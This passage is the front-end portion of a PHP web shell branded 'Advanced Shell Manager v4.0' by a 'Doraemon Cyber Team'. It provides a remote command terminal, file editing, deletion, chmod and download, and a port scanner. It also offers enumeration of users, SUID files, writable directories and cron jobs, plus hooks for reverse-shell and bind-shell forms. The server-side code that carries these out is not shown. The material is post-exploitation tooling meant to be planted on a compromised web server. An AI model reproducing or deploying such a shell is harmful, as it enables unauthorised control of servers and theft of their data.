                        <input type="hidden" name="api_request" value="port_scan">
                        <div class="form-group">
                            <label>Target:</label>
                            <input type="text" name="target" class="form-control" placeholder="Target IP or hostname" required>
                        </div>
                        <div class="form-group">
                            <label>Ports (comma-separated):</label>
                            <input type="text" name="ports" class="form-control" placeholder="e.g., 21,22,80,443,3389" required>
                        </div>
                        <button type="submit" class="btn">Scan Ports</button>
                    </form>
                    <div id="port-scan-result" class="command-result" style="display: none;"></div>
                </div>
            </div>
            <?php else: ?>
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Authentication Required</div>
                </div>
                <div class="shell-auth">
                    <p>You need to authenticate with the shell password to access these features.</p>
                </div>
            </div>
            <?php endif; ?>
        </div>

        <!-- Enumeration View -->
        <div id="enum-view" class="view-content" style="display: none;">
            <?php if (isset($_SESSION['shell_auth'])): ?>
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">System Enumeration</div>
                </div>
                <div class="tabs">
                    <div class="tab active" onclick="showTab('users')">Users</div>
                    <div class="tab" onclick="showTab('network')">Network</div>
                    <div class="tab" onclick="showTab('processes')">Processes</div>
                    <div class="tab" onclick="showTab('services')">Services</div>
                    <div class="tab" onclick="showTab('suid')">SUID Files</div>
                    <div class="tab" onclick="showTab('writable')">Writable Dirs</div>
                    <div class="tab" onclick="showTab('cron')">Cron Jobs</div>
                </div>
                <div id="users" class="tab-content active">
                    <button class="btn" onclick="runEnumeration('users')">Enumerate Users</button>
                    <div id="users-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="network" class="tab-content">
                    <button class="btn" onclick="runEnumeration('network')">Enumerate Network</button>
                    <div id="network-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="processes" class="tab-content">
                    <button class="btn" onclick="runEnumeration('processes')">Enumerate Processes</button>
                    <div id="processes-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="services" class="tab-content">
                    <button class="btn" onclick="runEnumeration('services')">Enumerate Services</button>
                    <div id="services-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="suid" class="tab-content">
                    <button class="btn" onclick="runEnumeration('suid')">Find SUID Files</button>
                    <div id="suid-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="writable" class="tab-content">
                    <button class="btn" onclick="runEnumeration('writable')">Find Writable Directories</button>
                    <div id="writable-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="cron" class="tab-content">
                    <button class="btn" onclick="runEnumeration('cron')">Check Cron Jobs</button>
                    <div id="cron-result" class="command-result" style="display: none;"></div>
                </div>
            </div>
            <?php else: ?>
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Authentication Required</div>
                </div>
                <div class="shell-auth">
                    <p>You need to authenticate with the shell password to access these features.</p>
                </div>
            </div>
            <?php endif; ?>
        </div>

        <!-- Crypto View -->
        <div id="crypto-view" class="view-content" style="display: none;">
            <?php if (isset($_SESSION['shell_auth'])): ?>
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Cryptography Tools</div>
                </div>
                <div class="tabs">
                    <div class="tab active" onclick="showTab('hash')">Hash Generator</div>
                    <div class="tab" onclick="showTab('encode')">Encode/Decode</div>
                </div>
                <div id="hash" class="tab-content active">
                    <form id="hash-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="hash">
                        <div class="form-group">
                            <label>Text:</label>
                            <textarea name="text" class="form-control" rows="5" placeholder="Enter text to hash" required></textarea>
                        </div>
                        <div class="form-group">
                            <label>Algorithm:</label>
                            <select name="algorithm" class="form-control">
                                <option value="md5">MD5</option>
                                <option value="sha1">SHA1</option>
                                <option value="sha256">SHA256</option>
                                <option value="sha512">SHA512</option>
                            </select>
                        </div>
                        <button type="submit" class="btn">Generate Hash</button>
                    </form>
                    <div id="hash-result" class="command-result" style="display: none;"></div>
                </div>
                <div id="encode" class="tab-content">
                    <form id="encode-form">
                        <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                        <input type="hidden" name="api_request" value="encode_decode">
                        <div class="form-group">
                            <label>Text:</label>
                            <textarea name="text" class="form-control" rows="5" placeholder="Enter text to encode/decode" required></textarea>
                        </div>
                        <div class="form-group">
                            <label>Action:</label>
                            <select name="action" class="form-control">
                                <option value="base64_encode">Base64 Encode</option>
                                <option value="base64_decode">Base64 Decode</option>
                                <option value="url_encode">URL Encode</option>
                                <option value="url_decode">URL Decode</option>
                                <option value="html_encode">HTML Encode</option>
                                <option value="html_decode">HTML Decode</option>
                            </select>
                        </div>
                        <button type="submit" class="btn">Process</button>
                    </form>
                    <div id="encode-result" class="command-result" style="display: none;"></div>
                </div>
            </div>
            <?php else: ?>
            <div class="panel">
                <div class="panel-header">
                    <div class="panel-title">Authentication Required</div>
                </div>
                <div class="shell-auth">
                    <p>You need to authenticate with the shell password to access these features.</p>
                </div>
            </div>
            <?php endif; ?>
        </div>

        <!-- File Editor Modal -->
        <div id="file-editor-modal" class="modal">
            <div class="modal-content">
                <span class="close" onclick="closeFileEditor()">&times;</span>
                <div class="panel-header">
                    <div class="panel-title" id="editor-title">File Editor</div>
                </div>
                <form id="file-editor-form">
                    <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                    <input type="hidden" name="api_request" value="save_file">
                    <input type="hidden" name="file" id="editor-file-path">
                    <div class="form-group">
                        <textarea name="content" id="editor-content" class="editor"></textarea>
                    </div>
                    <button type="submit" class="btn">Save</button>
                    <button type="button" class="btn btn-danger" onclick="closeFileEditor()">Cancel</button>
                </form>
            </div>
        </div>

        <div class="footer">
            <p>© 2023 Doraemon Cyber Team - Advanced Shell Manager v4.0 | For Professional Penetration Testing Only</p>
        </div>
    </div>

    <script>
        // Global variables
        let currentDir = '<?php echo $current_dir; ?>';
        let currentView = 'file-manager';
        let shellAuthenticated = <?php echo isset($_SESSION['shell_auth']) ? 'true' : 'false'; ?>;
        
        // Show notification
        function showNotification(message, type) {
            const notification = document.createElement('div');
            notification.className = `notification ${type}`;
            notification.textContent = message;
            document.body.appendChild(notification);
            
            setTimeout(() => {
                notification.remove();
            }, 3000);
        }
        
        // Show view
        function showView(viewName) {
            // Hide all views
            const views = document.querySelectorAll('.view-content');
            views.forEach(view => {
                view.style.display = 'none';
            });
            
            // Remove active class from all nav items
            const navItems = document.querySelectorAll('.nav a');
            navItems.forEach(item => {
                item.classList.remove('active');
            });
            
            // Show selected view
            document.getElementById(`${viewName}-view`).style.display = 'block';
            document.getElementById(`nav-${viewName}`).classList.add('active');
            
            currentView = viewName;
            
            // Load view-specific content
            if (viewName === 'file-manager') {
                loadFileList(currentDir);
            } else if (viewName === 'server-info') {
                loadServerInfo();
            }
        }
        
        // Show tab
        function showTab(tabName) {
            // Hide all tab contents in the current view
            const tabContents = document.querySelectorAll(`#${currentView}-view .tab-content`);
            tabContents.forEach(content => {
                content.classList.remove('active');
            });
            
            // Remove active class from all tabs in the current view
            const tabs = document.querySelectorAll(`#${currentView}-view .tab`);
            tabs.forEach(tab => {
                tab.classList.remove('active');
            });
            
            // Show selected tab content
            document.getElementById(tabName).classList.add('active');
            event.target.classList.add('active');
        }
        
        // Load file list
        function loadFileList(dir) {
            const formData = new FormData();
            formData.append('api_request', 'file_list');
            formData.append('dir', dir);
            formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
            
            fetch('', {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    currentDir = data.data.current_dir;
                    document.getElementById('current-dir').textContent = `Current Directory: ${currentDir}`;
                    
                    // Update breadcrumb
                    updateBreadcrumb(currentDir);
                    
                    // Update file list
                    updateFileList(data.data.dirs, data.data.files);
                    
                    // Update quick actions
                    updateQuickActions();
                } else {
                    showNotification(data.message || 'Failed to load file list', 'error');
                }
            })
            .catch(error => {
                showNotification('Request failed: ' + error.message, 'error');
            });
        }
        
        // Update breadcrumb
        function updateBreadcrumb(dir) {
            const breadcrumb = document.getElementById('breadcrumb');
            breadcrumb.innerHTML = '<a onclick="loadFileList(\'/\')">/</a>';
            
            const parts = dir.split('/').filter(part => part !== '');
            let path = '';
            
            parts.forEach(part => {
                path += '/' + part;
                breadcrumb.innerHTML += ` / <a onclick="loadFileList('${path}')">${part}</a>`;
            });
        }
        
        // Update file list
        function updateFileList(dirs, files) {
            const tbody = document.getElementById('file-list-body');
            tbody.innerHTML = '';
            
            // Add parent directory link if not in root
            if (currentDir !== '/') {
                const parentRow = document.createElement('tr');
                parentRow.innerHTML = `<td colspan="5"><a onclick="loadFileList('${currentDir.substring(0, currentDir.lastIndexOf('/')) || '/'}')">.. (Parent Directory)</a></td>`;
                tbody.appendChild(parentRow);
            }
            
            // Add directories
            dirs.forEach(dir => {
                const row = document.createElement('tr');
                row.innerHTML = `
                    <td><a onclick="loadFileList('${dir.path}')"><strong>${dir.name}/</strong></a></td>
                    <td>-</td>
                    <td>${dir.perms}</td>
                    <td>${dir.modified}</td>
                    <td class="file-actions">
                        <a onclick="loadFileList('${dir.path}')">Open</a>
                        <a onclick="deleteItem('${dir.name}', true)">Del</a>
                        <a onclick="renameItem('${dir.name}')">Rename</a>
                        <a onclick="chmodItem('${dir.name}')">Chmod</a>
                    </td>
                `;
                tbody.appendChild(row);
            });
            
            // Add files
            files.forEach(file => {
                const row = document.createElement('tr');
                row.innerHTML = `
                    <td>${file.name}</td>
                    <td>${file.size} bytes</td>
                    <td>${file.perms}</td>
                    <td>${file.modified}</td>
                    <td class="file-actions">
                        <a onclick="editFile('${file.path}')">Edit</a>
                        <a onclick="deleteItem('${file.name}', false)">Del</a>
                        <a onclick="renameItem('${file.name}')">Rename</a>
                        <a onclick="chmodItem('${file.name}')">Chmod</a>
                        <a onclick="downloadFile('${file.path}')">DL</a>
                    </td>
                `;
                tbody.appendChild(row);
            });
        }
        
        // Update quick actions
        function updateQuickActions() {
            const content = document.getElementById('quick-actions-content');
            content.innerHTML = `
                <div class="form-group">
                    <label>Quick Terminal:</label>
                    <form id="quick-terminal-form">
                        <input type="hidden" name="csrf_token" value="${document.querySelector('input[name="csrf_token"]').value}">
                        <input type="hidden" name="api_request" value="execute_command">
                        <input type="text" name="command" class="form-control" placeholder="Quick command...">
                        <select name="method" class="form-control" style="margin-top: 5px;">
                            <option value="auto">Auto Select</option>
                            <?php foreach ($available_methods as $method): ?>
                            <option value="<?php echo $method; ?>"><?php echo $method; ?></option>
                            <?php endforeach; ?>
                        </select>
                        <button type="submit" class="btn" style="margin-top: 10px;">Execute</button>
                    </form>
                    <div id="quick-terminal-result" class="command-result" style="display: none;"></div>
                </div>
            `;
            
            // Add event listener for quick terminal form
            document.getElementById('quick-terminal-form').addEventListener('submit', function(e) {
                e.preventDefault();
                
                const formData = new FormData(this);
                
                fetch('', {
                    method: 'POST',
                    body: formData
                })
                .then(response => response.json())
                .then(data => {
                    const resultDiv = document.getElementById('quick-terminal-result');
                    if (data.success) {
                        resultDiv.textContent = data.data;
                        resultDiv.style.display = 'block';
                    } else {
                        resultDiv.textContent = data.message || 'Command execution failed';
                        resultDiv.style.display = 'block';
                    }
                })
                .catch(error => {
                    showNotification('Request failed: ' + error.message, 'error');
                });
            });
        }
        
        // Load server info
        function loadServerInfo() {
            const formData = new FormData();
            formData.append('api_request', 'server_info');
            formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
            
            fetch('', {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    const content = document.getElementById('server-info-content');
                    content.innerHTML = '';
                    
                    for (const [key, value] of Object.entries(data.data)) {
                        const item = document.createElement('div');
                        item.className = 'info-item';
                        item.innerHTML = `<span class="info-label">${key}:</span> ${value}`;
                        content.appendChild(item);
                    }
                } else {
                    showNotification(data.message || 'Failed to load server info', 'error');
                }
            })
            .catch(error => {
                showNotification('Request failed: ' + error.message, 'error');
            });
        }
        
        // Edit file
        function editFile(filePath) {
            const formData = new FormData();
            formData.append('api_request', 'file_content');
            formData.append('file', filePath);
            formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
            
            fetch('', {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    document.getElementById('editor-file-path').value = filePath;
                    document.getElementById('editor-content').value = data.data;
                    document.getElementById('editor-title').textContent = `File Editor: ${filePath.split('/').pop()}`;
                    document.getElementById('file-editor-modal').style.display = 'block';
                } else {
                    showNotification(data.message || 'Failed to load file content', 'error');
                }
            })
            .catch(error => {
                showNotification('Request failed: ' + error.message, 'error');
            });
        }
        
        // Close file editor
        function closeFileEditor() {
            document.getElementById('file-editor-modal').style.display = 'none';
        }
        
        // Delete item
        function deleteItem(name, isDir) {
            if (confirm(`Are you sure you want to delete ${isDir ? 'directory' : 'file'} "${name}"?`)) {
                const formData = new FormData();
                formData.append('api_request', 'delete_file');
                formData.append('file', `${currentDir}/${name}`);
                formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
                
                fetch('', {
                    method: 'POST',
                    body: formData
                })
                .then(response => response.json())
                .then(data => {
                    if (data.success) {
                        showNotification(data.message, 'success');
                        loadFileList(currentDir);
                    } else {
                        showNotification(data.message || 'Failed to delete item', 'error');
                    }
                })
                .catch(error => {
                    showNotification('Request failed: ' + error.message, 'error');
                });
            }
        }
        
        // Rename item
        function renameItem(oldName) {
            const newName = prompt(`Enter new name for "${oldName}":`, oldName);
            if (newName && newName !== oldName) {
                const formData = new FormData();
                formData.append('api_request', 'rename');
                formData.append('oldname', oldName);
                formData.append('newname', newName);
                formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
                
                fetch('', {
                    method: 'POST',
                    body: formData
                })
                .then(response => response.json())
                .then(data => {
                    if (data.success) {
                        showNotification(data.message, 'success');
                        loadFileList(currentDir);
                    } else {
                        showNotification(data.message || 'Failed to rename item', 'error');
                    }
                })
                .catch(error => {
                    showNotification('Request failed: ' + error.message, 'error');
                });
            }
        }
        
        // Change permissions
        function chmodItem(name) {
            const currentPerms = prompt(`Enter new permissions for "${name}":`, '0755');
            if (currentPerms) {
                const formData = new FormData();
                formData.append('api_request', 'chmod');
                formData.append('file', name);
                formData.append('perm', currentPerms);
                formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
                
                fetch('', {
                    method: 'POST',
                    body: formData
                })
                .then(response => response.json())
                .then(data => {
                    if (data.success) {
                        showNotification(data.message, 'success');
                        loadFileList(currentDir);
                    } else {
                        showNotification(data.message || 'Failed to change permissions', 'error');
                    }
                })
                .catch(error => {
                    showNotification('Request failed: ' + error.message, 'error');
                });
            }
        }
        
        // Download file
        function downloadFile(filePath) {
            const formData = new FormData();
            formData.append('api_request', 'download');
            formData.append('file', filePath);
            formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
            
            fetch('', {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                if (data.success) {
                    // Create a blob from the base64 data
                    const byteCharacters = atob(data.data.content);
                    const byteNumbers = new Array(byteCharacters.length);
                    for (let i = 0; i < byteCharacters.length; i++) {
                        byteNumbers[i] = byteCharacters.charCodeAt(i);
                    }
                    const byteArray = new Uint8Array(byteNumbers);
                    const blob = new Blob([byteArray]);
                    
                    // Create a download link
                    const url = URL.createObjectURL(blob);
                    const a = document.createElement('a');
                    a.href = url;
                    a.download = data.data.name;
                    document.body.appendChild(a);
                    a.click();
                    document.body.removeChild(a);
                    URL.revokeObjectURL(url);
                    
                    showNotification('File downloaded successfully', 'success');
                } else {
                    showNotification(data.message || 'Failed to download file', 'error');
                }
            })
            .catch(error => {
                showNotification('Request failed: ' + error.message, 'error');
            });
        }
        
        // Run enumeration
        function runEnumeration(type) {
            const formData = new FormData();
            formData.append('api_request', 'enumerate');
            formData.append('enum_type', type);
            formData.append('csrf_token', document.querySelector('input[name="csrf_token"]').value);
            
            fetch('', {
                method: 'POST',
                body: formData
            })
            .then(response => response.json())
            .then(data => {
                const resultDiv = document.getElementById(`${type}-result`);
                if (data.success) {
                    resultDiv.textContent = data.data;
                    resultDiv.style.display = 'block';
                } else {
                    resultDiv.textContent = data.message || 'Enumeration failed';
                    resultDiv.style.display = 'block';
                }
            })
            .catch(error => {
                showNotification('Request failed: ' + error.message, 'error');
            });
        }
        
        // Initialize page
        document.addEventListener('DOMContentLoaded', function() {
            // Load initial file list
            loadFileList(currentDir);
            
            // Handle form submissions
            const forms = [
                'terminal-form', 'upload-form', 'mkdir-form', 'touch-form', 
                'create-executable-form', 'reverse-shell-form', 'bind-shell-form', 
                'port-scan-form', 'hash-form', 'encode-form', 'file-editor-form'
            ];
            
            forms.forEach(formId => {
                const form = document.getElementById(formId);
                if (form) {
                    form.addEventListener('submit', function(e) {
                        e.preventDefault();
                        
                        const formData = new FormData(this);
                        const resultDivId = formId.replace('-form', '-result');
                        const resultDiv = document.getElementById(resultDivId);
                        
                        fetch('', {
                            method: 'POST',
                            body: formData
                        })
                        .then(response => response.json())
                        .then(data => {
                            if (data.success) {
                                if (resultDiv) {
                                    if (data.data !== undefined) {
                                        resultDiv.textContent = data.data;
                                    } else {
                                        resultDiv.textContent = data.message || 'Operation completed successfully';
                                    }
                                    resultDiv.style.display = 'block';
                                }
                                
                                // Special handling for specific forms
                                if (formId === 'file-editor-form') {
                                    closeFileEditor();
                                    loadFileList(currentDir);
                                } else if (['mkdir-form', 'touch-form', 'create-executable-form', 'upload-form'].includes(formId)) {
                                    loadFileList(currentDir);
                                }
                                
                                showNotification(data.message || 'Operation completed successfully', 'success');
                            } else {
                                if (resultDiv) {
                                    resultDiv.textContent = data.message || 'Operation failed';
                                    resultDiv.style.display = 'block';
                                }
                                showNotification(data.message || 'Operation failed', 'error');
                            }
                        })
                        .catch(error => {
                            showNotification('Request failed: ' + error.message, 'error');
                        });
                    });
                }
            });
            
            // Handle shell authentication form
            const shellAuthForm = document.getElementById('shell-auth-form');
            if (shellAuthForm) {
                shellAuthForm.addEventListener('submit', function(e) {
                    e.preventDefault();
                    
                    // Submit the form normally to update session
                    this.submit();
                });
            }
        });
    </script>

    <?php
    // Handle logout
    if (isset($_GET['logout'])) {
        session_destroy();
        header('Location: ?');
        exit;
    }
    ?>
</body>
</html>